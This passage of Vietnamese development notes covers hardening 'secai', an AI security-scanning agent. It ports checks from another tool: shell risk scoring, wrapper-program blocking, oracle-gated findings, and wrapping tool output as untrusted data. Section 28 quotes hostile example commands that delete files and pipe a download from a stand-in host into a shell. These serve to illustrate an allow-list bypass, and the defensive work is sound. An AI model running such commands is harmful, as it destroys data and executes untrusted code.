SHA-256 xác định từ 3 trục, rỗng khi mơ hồ) giữ nguyên, nhưng KHÔNG port máy trích regex từ văn bản tự do của
ARTEX — `ScanFinding` của secai đã có `cwe`/`entry_point` là trường có cấu trúc, port lại regex để tái tạo cái
đã có sẵn chỉ thêm rủi ro, không thêm giá trị. Chỉ giữ regex-hint cho tham số (trục thứ 3, chưa có trường
riêng). Dùng cho lệnh CLI mới `secai scan-diff OLD.json NEW.json` (so hai lần scan khác nhau theo thời gian,
không cần LLM, giống `threats-diff` đã có). 7 test, kiểm cả `diff_scan_reports` phân loại đúng 4 nhóm.

**Port thứ ba, cùng ngày: `secai/risk_score.py` ← `intercept/risk.go`.** Chấm điểm rủi ro xác định (không
model) cho MỘT lệnh Bash sắp chạy — cộng dồn theo tín hiệu regex (phá huỷ, đổi quyền, đọc secret, exfiltrate,
reverse shell, scanner mạng, ghi file). ARTEX dùng để xếp hạng yêu cầu chờ người duyệt; secai không có hàng
chờ duyệt (agent chạy không giám sát trong sandbox đã có ngân sách) nên port lại thành tín hiệu ĐỘC LẬP THỨ HAI
cho `--shell`, cạnh `--shell-allow` (allow-list xét hình dạng, risk score xét nội dung). Chỉ port nhánh Bash —
ARTEX còn chấm Write/Edit/WebFetch/MCP vì bộ tool của nó rộng hơn; mỗi tool của secai đã được gate theo cách
riêng phù hợp, chỉ `run_in_target` mới chạy nguyên văn chuỗi agent viết nên chỉ nhánh đó đáng port. Luôn báo
điểm risk lại cho model (minh bạch miễn phí); `--shell-max-risk` (opt-in) mới thực sự chặn. 38 test dịch từ
`intercept/risk_test.go` (nhánh Bash/shell_send) — pass hết lần đầu, + 2 test wiring mới.

Suite đầy đủ xanh sau cả 3 port trong ngày: 1309 passed (nhanh) + 19 passed (Docker, toàn bộ).

**Port thứ tư, cùng ngày: `DiscoveryArtifact` ← `agent/discovery_gate.go` — lần ĐẦU TIÊN một port đóng một lỗ
hổng secai chưa có cách nào chặn trước đó** (3 port trước chỉ thêm năng lực mới hoặc tín hiệu bổ sung). Ở chế
độ agent tự khám phá attack surface (không có `--review`), nếu agent kết luận "đã dò hết route" sau vài path
đoán mò đều 404, KHÔNG CÓ GÌ trong pipeline hiện tại bắt được lời kết luận quá tay đó —
`enforce_entry_point_coverage` chỉ đảm bảo route trong MAP ĐÃ BIẾT được nhắc tới, vô dụng khi map đó do chính
agent tự nghĩ ra. ARTEX bắt phải có 5 bằng chứng (wordlist thật ≥50 mục, nested path, tham số đã thử, ma trận
method, đọc docs/JS tĩnh) trước khi được tuyên bố route space cạn. KHÔNG port máy khớp host đa-task của ARTEX
(một `secai scan` luôn chỉ có một target). Nối vào CẢ BA pipeline (`keep_traceable`, `agent_scan`,
`agent_scan_planned`) cùng kiểu demote đã có (`keep_coverage_cited`), và thêm đoạn dạy prompt — không có đoạn
dạy, gate sẽ không bao giờ kích hoạt vì agent chưa biết khái niệm risk_area này tồn tại. 15 test mới.

**Giới hạn ghi nhận, không phải phát hiện mới:** `agent_scan_planned`'s PLANNER hiện giả định luôn có map sẵn,
chưa có hướng dẫn tự khám phá như `agent_scan` (vòng lặp đơn) có — lỗ hổng này có từ TRƯỚC khi làm thay đổi
hôm nay (kiến trúc planner/worker tự nó chưa hỗ trợ tự khám phá), không phải do DiscoveryArtifact gây ra.

## 27. Port thứ năm cùng đợt: sổ ghi năng lực khai thác (`secai/capability_ledger.py`) ← `agent/capability.go`, 2026-11-29

Sau khi khảo sát `intercept/argv_compound.go` (mô hình allow/deny/ask ba mức, đã ghi ở §26 là để dành vòng sau
vì quá lớn so với giá trị thêm ngay lúc này) và `agent/capability.go` (244 dòng), chọn port `capability.go`
trước: đây là phần GẦN NHẤT với điều người dùng hỏi ban đầu ("copy cả kiến trúc hệ thống") mà vẫn gọn đủ để
làm trong một vòng — một "sổ ghi năng lực khai thác" giúp planner nhớ nó đã CHIẾM được quyền gì trên target
(vd "có thể đọc đơn hàng của người khác") và đâu là hướng đã CHỨNG MINH là ngõ cụt, thay vì mỗi vòng lại dò lại
từ đầu hoặc thử lại một hướng đã biết là vô dụng.

**Khác biệt cố ý so với ARTEX, không phải thiếu sót:** ARTEX để chính AGENT tự gọi tool `record_capability` và
tự xác nhận trạng thái "held" (đã chiếm được) bằng văn bản evidence/confidence TỰ VIẾT — agent là nguồn sự
thật duy nhất cho sổ của chính nó. secai KHÔNG để model tự xác nhận sự thật ở bất kỳ đâu khác trong dự án này
(`scan_gate`, `keep_cited`, toàn bộ cách `run_oracle` được thiết kế) nên ở đây cũng vậy: một năng lực chỉ được
ghi "held, verified=True" khi CHÍNH ORCHESTRATOR (`agent_scan_planned`, không phải planner hay worker) thấy
tầng oracle đã CONFIRMED cái finding chứng minh cho nó — `Intent.gains` chỉ là một chú thích kế hoạch của
planner, không phải lời tự nhận được tin ngay. Việc ĐÓNG một năng lực (status=closed, chứng minh là ngõ cụt)
thì vẫn để planner quyết — đây là việc xét đoán trên dữ kiện đã có trong vòng, không phải một tuyên bố sự
thật mới, nên không cần qua tầng oracle.

**Không port:** trạng thái "required" (ARTEX ghi riêng một dòng cho "đang cần X cho mục tiêu Y", hữu ích cho
một chiến dịch nhiều task kéo dài — planner của secai đã tự nhiên thể hiện điều đó mỗi vòng qua `consumes`,
không cần dòng riêng tồn tại lâu dài để rồi lỗi thời). Cơ chế strict/shadow của ARTEX chặn một LỆNH GỌI TOOL;
planner của secai không có tool nào cả (chỉ xuất JSON có cấu trúc), nên tương đương ở đây là có DỊCH ĐI MỘT
INTENT hay không — mặc định (shadow) vẫn chạy kèm cảnh báo ghi vào todolist; `--capability-strict` (hoặc
`SECAI_CAPABILITY_STRICT=1`) bỏ qua hẳn.

Test: 11 test thuần (`tests/test_capability_ledger.py`, không cần Docker) + 3 test Docker thật trong
`tests/test_agent_scan_planned.py` (một năng lực chỉ được ghi nhận sau một lệnh `run_oracle` THẬT xác nhận
IDOR trên samples/vuln_shop qua `cross_identity_read`; đóng một năng lực rồi tiêu thụ nó ở cả hai chế độ
shadow/strict) + 1 test markdown. Suite đầy đủ xanh: 1336 passed/1 skipped (nhanh) + Docker đầy đủ (xem
docs/changelog.md). Chưa đo được gì (chưa chạy với model thật) — giống mọi port trước trong đợt này.

## 28. `intercept/argv_compound.go` — không port nguyên văn, nhưng tìm ra và vá một lỗ hổng thật trong `argv_rules.py`, 2026-11-29

Người dùng xác nhận tiếp tục ("làm hết đi") sau khi xem tóm tắt vòng 7, trong đó `argv_compound.go` (1156
dòng) là ứng viên DUY NHẤT còn lại. Đọc kỹ toàn bộ file trước khi quyết định port thế nào — không port nguyên
văn 1156 dòng, vì lý do kiến trúc rõ ràng, không phải ngại việc: `argv_compound.go` tồn tại để phục vụ mô hình
chính sách CHO PHÉP MẶC ĐỊNH của ARTEX (allow trừ khi một luật deny/ask khớp, kể cả khi lệnh nguy hiểm bị CHÔN
bên trong một wrapper như `bash -c`/`env`/`find -exec`) — nó PHẢI "nhìn xuyên" wrapper để bắt được thứ lẽ ra bị
bỏ lọt. `--shell-allow` của secai thì NGƯỢC LẠI: mặc định CHẶN, chỉ cho qua khi khớp CHÍNH XÁC một prefix đơn
giản, mọi hình dạng khác bị từ chối thẳng — mô hình này KHÔNG CẦN bộ máy AST-walking để an toàn.

Nhưng đọc kỹ phát hiện `argv_rules.py` (đã port tuần trước) vẫn có MỘT LỖ HỔNG THẬT: `_WRAPPERS` (danh sách
chương trình bị từ chối thẳng vì "chạy argv của chính nó như một lệnh khác") chỉ có 5 tên
(`command`/`builtin`/`env`/`exec`/`eval`) — thiếu `bash`/`sh`/`zsh`/... và một loạt tiện ích process-control
(`sudo`, `timeout`, `nice`, `flock`, `xargs`, ...). Hậu quả cụ thể: `--shell-allow '["bash"]'` (một entry hoàn
toàn hợp lý — người dùng muốn cho agent chạy script một dòng) sẽ khớp
`bash -c "rm -rf /; curl evil.example/x | sh"` vì `argv_prefix()` chỉ nhìn tới `["bash"]` (arity 1, "bash"
không có trong bảng ARGV_ARITY) — TOÀN BỘ payload chạy qua, không bị kiểm tra gì thêm. Cùng lỗ hổng xảy ra với
`find -exec`: `find /tmp -exec rm -rf /important \;` không cần `{}` và không có ký tự metachar nào cả, nên
không bị chặn bởi scan metachar sẵn có — nếu `find` được allow-list (đã có sẵn trong ARGV_ARITY mặc định vì là
công cụ recon hữu ích), lệnh `rm -rf` thật sự chạy.

**Cách vá, KHÔNG phải port cơ chế của ARTEX:** ARTEX giải quyết bằng cách unwrap rồi kiểm tra LẠI lệnh bên
trong theo CÙNG một luật — nhưng secai không có "luật bên trong" nào để kiểm lại trong một allow-list phẳng.
Cách đúng với kiến trúc secai là: mở rộng `_WRAPPERS` để từ chối THẲNG toàn bộ các chương trình ARTEX's
`wrapperSpecs`/`isShellWrapper` công nhận là "chạy lệnh được bọc qua argv hoặc chuỗi `-c`/`-S`" — đúng cách đối
xử mà 5 tên cũ đã có, không phải unwrap-rồi-cho-qua-có-điều-kiện. `find` thì KHÔNG đưa vào `_WRAPPERS` (vẫn
allow-list được bình thường) — chỉ riêng 4 flag `-exec`/`-execdir`/`-ok`/`-okdir` bị chặn, giống cách
`findExecMatches` của ARTEX cũng tách `find` ra xử lý riêng thay vì gộp vào `wrapperSpecs` chung.

24 chương trình mới vào `_WRAPPERS`: `sh`/`bash`/`zsh`/`dash`/`ksh`/`fish` (shell -c), `sudo`/`doas` (nâng
quyền), `timeout`/`nice`/`nohup`/`ionice`/`taskset`/`chrt`/`setsid`/`stdbuf`/`watch` (process-control),
`flock`/`parallel`/`xargs`/`strace`/`ltrace`/`chroot`/`busybox` (argv relay khác). 33 test mới
(`tests/test_argv_rules.py`): từ chối cả 24 chương trình mới, test hồi quy cụ thể xác nhận
`bash -c "rm -rf /..."` không còn khớp `["bash"]` nữa (lỗ hổng được đóng), 5 ca `find -exec` family bị chặn, 3
ca `find` thường (không `-exec`) vẫn chạy bình thường. Suite đầy đủ xanh (xem docs/changelog.md).

**Bài học phương pháp:** "làm hết đi" không có nghĩa là chép nguyên văn mọi dòng code — phần giá trị thật của
`argv_compound.go` không nằm ở bộ máy AST-walking (không khớp kiến trúc secai), mà ở DANH SÁCH chương trình nó
đã xác định là nguy hiểm khi dùng làm wrapper. Tách đúng "ý tưởng cốt lõi" khỏi "cơ chế cụ thể" rồi áp đúng
cơ chế vào kiến trúc đích là cách port đúng, không phải dịch tay 1156 dòng cho một mô hình chính sách khác hẳn.

## 29. Khảo sát toàn bộ 113K dòng còn lại của ARTEX (27/29 package chưa từng đụng tới), 2026-11-29

Sau §28, người dùng hỏi thẳng: "đã copy toàn bộ kiến trúc cách hoạt động chưa" — câu trả lời thật là CHƯA: 5
port + vài ý tưởng trước đó mới chỉ chạm 2 trong 29 package (`agent/`, `intercept/`), chưa tới 1% trong số
113.223 dòng Go (không tính test) của ARTEX. Đã nói thẳng con số này với người dùng thay vì để họ tưởng
"xong rồi", rồi hỏi họ có muốn khảo sát hết phần còn lại không — họ chọn "khảo sát toàn bộ".

**Phương pháp:** chạy 4 fork song song (mỗi fork tự clone ARTEX về máy riêng, đọc thật sự — không chỉ đoán từ
tên file/package như một lần suýt sai với `capability.go` trước đây), chia đều 27 package còn lại:
- Fork A: `db/` (69 file, toàn bộ schema.sql)
- Fork B: `agent/` phần còn lại + toàn bộ `traffic/` (92 file)
- Fork C: `server/` (111 file) + `intercept/`/`guard/`/`egress/` còn lại (135 file)
- Fork D: 16 package nhỏ còn lại (notify, chatbridge, sidequestion, mcphttp, llmpool, llmrec, config, report,
  evidence, enrich, knowledge, archivestore, hardening, skills, cmd, web, extension) + mọi doc/*.md chưa đọc

**Kết luận chính, ~95% codebase: xác nhận KHÔNG áp dụng được, có lý do kiến trúc rõ ràng cho từng phần** —
không phải "lười khảo sát", mà vì ARTEX là một DỊCH VỤ chạy dài hạn, nhiều người vận hành, nhiều mục tiêu
cùng lúc (HTTP API ~270 route, Postgres đa-tenant, hàng đợi phê duyệt con người, kênh báo động vận hành viên,
MITM proxy bắt traffic tuỳ ý, trình duyệt extension), còn secai luôn là MỘT lần scan, MỘT target trong
sandbox, không giám sát, có ngân sách cứng. Chi tiết xem báo cáo gốc của từng fork (đã tóm tắt trong hội
thoại); đáng chú ý: `intercept/intercept.go` (999 dòng, "Judge" — bộ máy allow/deny/ask thật) hoá ra chỉ là
lớp điều phối quanh MỘT HÀNG ĐỢI CHỜ NGƯỜI DUYỆT, còn các "nguyên liệu" nó dùng (argv, risk score) đã port rồi
từ §26-27; `server/engine.go`'s "quiet mode" (bỏ qua vòng lập kế hoạch dư thừa) chỉ giải quyết vấn đề NHIỀU
WORKER CHẠY SONG SONG — `agent_scan_planned` là tuần tự, không có vấn đề đó để giải quyết.

**5 ý tưởng nhỏ, có giới hạn rõ, thật sự đáng lấy** (idea-only — không có code Go dịch được 1:1 như
argv.go/risk.go/finding_fingerprint.go trước đây):

1. `db/schema.sql`'s `coverage_ledger` outcome "reported" (khoá `UNIQUE(task_id, surface, risk_area)` khiến
   planner không thử lại một risk area đã có finding, cùng cách nó không thử lại risk area đã "sạch"). secai
   không có DB để enforce bằng schema, và thêm một CoverageOutcome mới sẽ MÂU THUẪN với quy tắc đã có từ
   trước ("risk area đã có finding thì không cần coverage row riêng" — xem `WorkerResult`'s docstring) — nên
   cách vá đúng là THÊM VÀO PROMPT của `PLANNER_SYSTEM`, cùng loại hướng dẫn "đừng lặp lại" nó đã có sẵn.
2. `agent/bbot_ingest.go`'s kỷ luật (chỉ trường có kiểu/đã kiểm mới được hành động; văn bản tự do luôn là dữ
   liệu trơ) — khi đi kiểm lại theo tinh thần này, phát hiện `secai/external_scanners.py`'s `run_scanner` là
   TOOL DUY NHẤT trong cả dự án trả JSON thô, không qua `wrap_artifact` (mọi tool khác — http_request,
   run_oracle, đọc file — đều đã qua ranh giới tin cậy này). Vá bằng cách bọc giống mọi nơi khác.
3. `agent/tools.go`'s `addFinding` dedup (LLM tự phán đoán) — secai đã có nhận dạng xác định cho đúng câu hỏi
   này (`finding_fingerprint.py`, trước đây chỉ nối vào lệnh `scan-diff` so 2 LẦN SCAN KHÁC NHAU) — áp dụng
   thêm vào nơi duy nhất trong MỘT lần scan chưa dùng tới: 2 intent khác nhau cùng tình cờ tìm lại một lỗi
   không còn nhân đôi báo cáo dưới 2 id khác nhau nữa.
4. `agent/terminalreason.go`'s ~10 lý do một worker kết thúc (hết lượt/timeout/lỗi model/hook chặn/...) —
   rút gọn về đúng 1 phân biệt còn ý nghĩa cho một vòng lặp TUẦN TỰ, không đồng thời:
   `BudgetExhausted` (ngân sách chung thật sự hết, dừng tất cả) khác với mọi `LLMError` khác (một worker kẹt,
   bỏ qua, làm tiếp intent kế tiếp thay vì sập cả phần scan còn lại — ngân sách đã được trừ đúng dù thế nào).
5. `llmpool` (health.go's circuit breaker + pool.go's chuỗi failover có thứ tự) — port thành
   `secai/llm_pool.py`, xem docstring riêng của module để biết chi tiết phần nào port/không port. Động lực
   là vấn đề THẬT đã gặp: một key duy nhất hết quota giữa chừng, không có gì để chuyển sang (ghi nhận 2 lần
   trong bộ nhớ dự án). Opt-in qua `SECAI_LLM_FALLBACK`/`--llm-fallback`; không set thì không đổi gì cả.

**Ngoài 5 ý tưởng trên, người dùng tách riêng yêu cầu thêm 2 việc nữa** (không phải lỗ hổng tìm thấy, mà
quyết định mở rộng phạm vi): hỗ trợ MCP và PoE phân cấp.

**MCP tool support (`secai/mcp_client.py`) ← `mcphttp` package.** Đây là NĂNG LỰC MỚI thật sự, không phải vá
lỗ hổng — mọi tool khác của `--agent` đều bị giới hạn trong MỘT container sandbox; một MCP server là do người
vận hành cấu hình và được gọi qua mạng mở, lần đầu mở rộng phạm vi hoạt động ra ngoài sandbox. Port đúng giao
thức dây (JSON-RPC 2.0 qua HTTP POST, bắt tay `initialize`, `tools/list`, `tools/call`, header
`Mcp-Session-Id`, cách đặt tên `mcp__<server>__<tool>`), KHÔNG port: transport SSE cũ trước 2025 (chỉ làm
Streamable HTTP, bản hiện hành), bảo vệ DNS-tại-thời-điểm-dial (ARTEX's `PinnedDialer`/`blockInternalDial` —
dùng lại `check_base_url` đã có sẵn cho `--base-url`, giữ đúng mức secai đã chấp nhận ở chỗ khác thay vì bịa
ra một chuẩn chặt hơn chỉ riêng cho MCP), và tầng "hỏi người dùng" (secai's `--agent` vốn đã chạy không giám
sát; cờ `--mcp-servers` tự nó, nêu tên server cụ thể từ trước, chính là sự đồng ý của người vận hành). Opt-in
qua `--mcp-servers`/`SECAI_MCP_SERVERS`; không set thì không có tool MCP nào cả. Mọi kết quả tool vẫn qua
`wrap_artifact` như mọi tool khác.

Test: 10 test thuần (`tests/test_mcp_client.py`, server HTTP giả cục bộ thật — không phải MCP server thật
nhưng là round-trip HTTP thật) + 8 test validate `parse_mcp_servers` (`tests/test_settings.py`) + 1 test
Docker thật (`tests/test_agent.py` — agent gọi tool MCP qua đường tool-call bình thường, kết quả wrap đúng).

**PoE phân cấp** (`ScanFinding.poe_level`/`poe_rationale`/`poe_note`) ← ARTEX's PoE scale
(`agent/finding_workflow.go`, `report/quality.go`'s `Quality.PoE`). Giữ nguyên Ý NGHĨA thang điểm 0-4 (0 =
chưa đánh giá; 1 = lỗi/timing/khác biệt phản hồi; 2 = thao túng cấu trúc; 3 = dữ liệu thật bị trích xuất; 4 =
tác động nghiêm trọng). KHÔNG port `VerificationStatus` 5 trạng thái và quy trình `update_finding_report` của
ARTEX (model tự khai poe_level rồi một tool/người khác xác minh sau) — secai đã có đúng MỘT trục "có thật hay
không" rồi (`ScanFinding.status: exploited|hypothesis`, do CODE đặt từ oracle confirm hoặc `quote_verified`,
không bao giờ do model) nên dùng LẠI chính trục đó làm điều kiện: `keep_poe_honest()` (mới,
`secai/dynamic_scan.py`) giới hạn `poe_level` tối đa 2 trừ khi `status == "exploited"`, bất kể model khai gì,
lý do ghi vào `poe_note` — đúng kỷ luật "code quyết định, không phải model" mà `f.oracle`/`f.status` đã áp
dụng từ trước, không phải một quy trình xác minh mới. `Counterevidence` của ARTEX không bị trùng lặp —
`ScanFinding.counterevidence` của secai đã có từ trước, phủ đúng ý đó rồi.

Nối vào cả 3 đường hoàn thiện report (`dynamic_scan.py`'s `keep_traceable` cho scan không agent,
`agent_scan`, `agent_scan_planned`), ngay sau `keep_coverage_consistent`/`keep_secure_entry_points_consistent`
— đúng lúc `status` đã chốt xong, bất kể cách nó được xác nhận (oracle trong agent mode, hay `quote_verified`
trong đường xác định). Thêm đoạn dạy ngắn vào `PROOF_DISCIPLINE` (agent mode) và `JUDGE_SYSTEM` (đường không
agent) để model thực sự khai trường này, không chỉ dựa vào mô tả schema. Markdown report thêm cột "PoE" vào
bảng tóm tắt và dòng chi tiết + rationale/note khi có.

Test: 7 test cho `keep_poe_honest` (cap khi chưa confirm, giữ nguyên khi đã confirm, không đụng level ≤2,
clamp giá trị ngoài khoảng, xác nhận nối đúng vị trí trong cả keep_traceable/agent_scan/agent_scan_planned) +
2 test render markdown (`tests/test_dynamic_scan.py`).

Test, suite, commit: xem docs/changelog.md (2026-11-29).

## 30. "Tìm ra nhiều lỗ hổng hơn": worker song song, ngân sách mặc định lớn hơn cho planner, so sánh kỹ thuật xác nhận của ARTEX, 2026-11-29

Sau khi làm rõ qua lại ("kiến trúc ARTEX" ≠ thứ giúp tìm nhiều lỗ hổng hơn — xem hội thoại), người dùng chốt
mục tiêu thật: TĂNG KHẢ NĂNG TÌM LỖ HỔNG của secai, chọn 3 hướng: worker chạy song song (như ARTEX), tăng
ngân sách/thời gian, và so sánh thêm kỹ thuật xác nhận của ARTEX.

**1. Worker chạy song song** (`secai/agents.py`'s `agent_scan_planned`, tham số mới `max_concurrent_workers`/
`--worker-concurrency N`, ý tưởng từ `server/engine.go`'s động cơ nhiều worker goroutine). Mặc định N=1 (y hệt
trước đây, tuần tự); N>1 cho tối đa N intent trong cùng một round chạy LUỒNG (thread) riêng cùng lúc, thăm dò
nhiều hướng hơn trong cùng ngân sách thời gian thực. Việc GHÉP kết quả (dedup, coverage, sổ ghi năng lực,
todolist) luôn chạy trên LUỒNG CHÍNH, từng worker một, ngay khi nó xong (`as_completed`) — nên không cơ chế
sổ sách nào của secai cần khoá cả.

**Điều kiện tiên quyết bắt buộc phải làm trước** (secai chưa bao giờ đa luồng trước đây): rà toàn bộ đối tượng
dùng chung mà một worker có thể đụng vào, thêm khoá nơi còn thiếu — `Budget` (`secai/agent.py`, khoá quanh
`charge`/`remaining` vốn là đọc-sửa-ghi không an toàn dưới GIL), `LLM`/`OpenAICompatLLM`'s `usage` dict
(`secai/llm.py`, `secai/providers.py`), `CircuitBreaker` (`secai/llm_pool.py`). `TargetHTTP` thì ĐÃ an toàn từ
trước (dựng sẵn cho oracle `race_condition` tự nó đã gửi request song song). Một điểm không chính xác CHẤP
NHẬN ĐƯỢC, ghi rõ trong docstring: mỗi worker tự "chụp" ngân sách còn lại lúc NÓ bắt đầu, nên N worker khởi
động gần như cùng lúc có thể cùng vượt mức tối đa (N-1) lần `--worker-max-steps` trước khi vòng sau thấy đúng
số dư thật — một độ trễ nhỏ chấp nhận được trên một giới hạn tài nguyên, không phải ranh giới an toàn.

Test: 2 test Docker thật — một chứng minh CHỒNG LẤP thời gian thật (mỗi worker ngủ 1s, so khớp qua CHÍNH cửa
sổ thời gian ngủ của từng intent chứ không đo tổng thời gian cả hàm, vì thời gian đó còn gồm cả overhead khởi
động/dọn container Docker không liên quan — bài học rút ra sau 3 lần chạy thất bại vì đo sai chỗ), một chứng
minh dedup vẫn đúng khi 2 worker hoàn thành gần như đồng thời (dùng id request THẬT đọc lại từ history thay vì
hardcode, vì ai nhận được id nào là một cuộc đua không xác định trước). Cộng 1 test đo chịu tải
(`test_budget_charge_is_safe_under_concurrent_worker_threads`, `tests/test_agent.py`).

**2. Ngân sách mặc định lớn hơn cho `--planner`** (`secai/cli.py`): `--max-steps`/`--agent-timeout` giờ có mặc
định RIÊNG cho `scan --agent --planner` (200 bước / 3600s, thay vì 30 bước / 1800s của vòng lặp đơn) khi người
dùng không truyền tay — vì planner chia SỐ BƯỚC CHUNG ĐÓ cho cả chính nó lẫn MỌI worker, nên mặc định cũ (tính
cho một vòng lặp liên tục duy nhất) chỉ đủ cho 1-2 worker dùng hết phần `--worker-max-steps` của mình trước
khi cạn — còn xa mới chạm tới tiềm năng thật của `--planner-rounds`/`--intents-per-round`. Cách làm: đổi default
argparse thành `None`, rồi NGAY SAU parse_args mới chọn: còn `None` (nghĩa là người dùng không gõ tay) thì
dùng mặc định lớn nếu đang `scan --planner`, mặc định cũ nếu không — một giá trị người dùng gõ tay (kể cả
trùng với mặc định cũ) không bao giờ bị ghi đè. `--planner-rounds` (6→10), `--worker-max-steps` (12→15) cũng
tăng. 4 test mới (`tests/test_cli.py`, file test CLI đầu tiên của dự án) xác nhận cả 2 chế độ + trường hợp
người dùng gõ tay không bị ghi đè.

**3. So sánh kỹ thuật xác nhận lỗ hổng của ARTEX với `secai/oracles.py`** — tìm cụ thể xem ARTEX có hàm nào
TỰ GỬI payload+control rồi TỰ SO SÁNH kết quả thật (như `cross_identity_read`, `sql_boolean` của secai)
không. KHÔNG CÓ. `server/finding_verification.go`'s `assessFindingVerification` (thứ gần nhất ARTEX có) chỉ
kiểm: (a) AGENT đã tự gán nhãn một số traffic trước đó là baseline/proof/verification/supporting (tự nó phán
đoán đâu là một phép so sánh hợp lệ), (b) agent tự khai `poe_level >= 3`, (c) một câu trích agent đưa ra xuất
hiện nguyên văn trong traffic agent tự chọn. Không có đoạn code nào trong ARTEX tự gửi một cặp payload+control
rồi tự phán — mọi "xác nhận" đều dựa vào LỜI TỰ KHAI của agent về việc nó đã kiểm tra đúng cách. Đây là chỗ
DUY NHẤT so sánh đi ngược hướng: tầng oracle của secai đã CHẶT CHẼ HƠN cơ chế xác nhận của chính ARTEX, đúng
ở loại lỗ hổng khó chứng minh nhất bằng một câu trích đơn (IDOR/bypass quyền/mọi CWE dạng so sánh) — không
port gì thêm ở đây, và không cần phải port.

Suite đầy đủ xanh sau cả 3 việc: xem docs/changelog.md (2026-11-29).
